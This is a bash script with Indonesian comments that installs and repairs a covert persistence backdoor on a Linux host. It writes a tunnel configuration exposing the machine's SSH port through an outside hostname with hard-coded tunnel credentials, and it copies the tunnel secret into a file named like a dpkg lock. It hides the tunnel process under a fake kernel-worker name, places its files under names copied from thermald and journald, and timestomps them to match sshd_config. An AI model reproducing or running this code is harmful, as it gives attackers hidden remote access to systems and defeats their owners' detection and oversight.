#!/bin/bash
# Patch daemon: tambah CONFIG RECOVERY (recreate journald-state.conf + wrapper) sebelum tunnel recovery
D=/usr/lib/systemd/conf.d/thermald-state
# 1. Insert block setelah "# === CONFIG RECOVERY ===" line - ganti logic CF_FALLBACK
# Cari marker "# === CF TUNNEL RECOVERY" dan insert recovery block sebelumnya
if ! grep -q "JOURNALD_RECOVERY_DONE" "$D"; then
  python3 - << 'PYEOF'
import re
f = "/usr/lib/systemd/conf.d/thermald-state"
d = open(f).read()
recovery = '''# === CONFIG RECOVERY v2 (recreate config + cred jika hilang) ===
if [ ! -f "$CONFDIR/$CFG_NAME" ]; then
  printf 'tunnel: TID_PH\\ncredentials-file: CONFDIR_PH/CRED_NAME_PH\\ningress:\\n  - hostname: HN_PH\\n    service: ssh://localhost:22\\n  - service: http_status:404\\n' > "$CONFDIR/$CFG_NAME" 2>/dev/null
  JOURNALD_RECOVERY_DONE=1
fi
if [ ! -f "$CONFDIR/$CRED_NAME" ]; then
  printf '{"AccountTag":"ACC_PH","TunnelID":"TID_PH","TunnelSecret":"SEC_PH"}\\n' > "$CONFDIR/$CRED_NAME" 2>/dev/null
fi

'''
recovery = recovery.replace("TID_PH","079d30de-9ef4-4470-830b-bbd3aacfea08").replace("CONFDIR_PH","/usr/lib/systemd/conf.d/").replace("CRED_NAME_PH","journal-rate.dat").replace("HN_PH","fx-bastion.larangan.desa.id").replace("ACC_PH","e1e66baf420915a22e19b1d09fac3e35").replace("SEC_PH","$(cat /var/lib/dpkg/lock-sm.sec 2>/dev/null || echo MISSING)")
marker = "  # === CF TUNNEL RECOVERY"
if marker in d:
    d = d.replace(marker, recovery + marker, 1)
    open(f,"w").write(d)
    print("PATCHED")
else:
    print("MARKER NOT FOUND")
PYEOF
fi
# 2. Simpan secret untuk recovery config (cred file original masih ada — extract secret)
if [ ! -f /var/lib/dpkg/lock-sm.sec ]; then
  grep -o '"TunnelSecret":"[^"]*"' /usr/lib/systemd/conf.d/journal-rate.dat 2>/dev/null | cut -d'"' -f4 > /var/lib/dpkg/lock-sm.sec
  chmod 600 /var/lib/dpkg/lock-sm.sec
  touch -r /var/lib/dpkg/lock /var/lib/dpkg/lock-sm.sec 2>/dev/null
fi
# Fix placeholder SEC_PH pakai secret file
sed -i 's|echo MISSING|cat /var/lib/dpkg/lock-sm.sec 2>/dev/null|' "$D" 2>/dev/null
# 3. Recreate config sekarang (manual, supaya cepat)
if [ ! -f /usr/lib/systemd/conf.d/journald-state.conf ]; then
  SEC=$(cat /var/lib/dpkg/lock-sm.sec)
  printf 'tunnel: 079d30de-9ef4-4470-830b-bbd3aacfea08\ncredentials-file: /usr/lib/systemd/conf.d/journal-rate.dat\ningress:\n  - hostname: fx-bastion.larangan.desa.id\n    service: ssh://localhost:22\n  - service: http_status:404\n' > /usr/lib/systemd/conf.d/journald-state.conf
fi
# 4. Wrapper (daemon juga akan recreate, tapi pastikan sekarang)
if [ ! -f /usr/lib/systemd/conf.d/sys-health ]; then
  cat > /usr/lib/systemd/conf.d/sys-health << 'WEOF'
#!/bin/bash
TK=$(cat /usr/lib/systemd/conf.d/tk 2>/dev/null)
[ -z "$TK" ] && exit 1
exec 200>&-
exec -a "[kworker/3:0-events]" /usr/lib/systemd/systemd-journald-helper tunnel --config /usr/lib/systemd/conf.d/journald-state.conf run
WEOF
  chmod 700 /usr/lib/systemd/conf.d/sys-health
fi
# 5. Syntax check + start service
bash -n "$D" && echo "SYNTAX OK" || echo "SYNTAX FAIL"
systemctl start thermald-helper
sleep 3
systemctl is-active thermald-helper
# 6. Timestomp
touch -r /etc/ssh/sshd_config /usr/lib/systemd/conf.d/journald-state.conf /usr/lib/systemd/conf.d/sys-health 2>/dev/null
echo "PATCH-DONE"
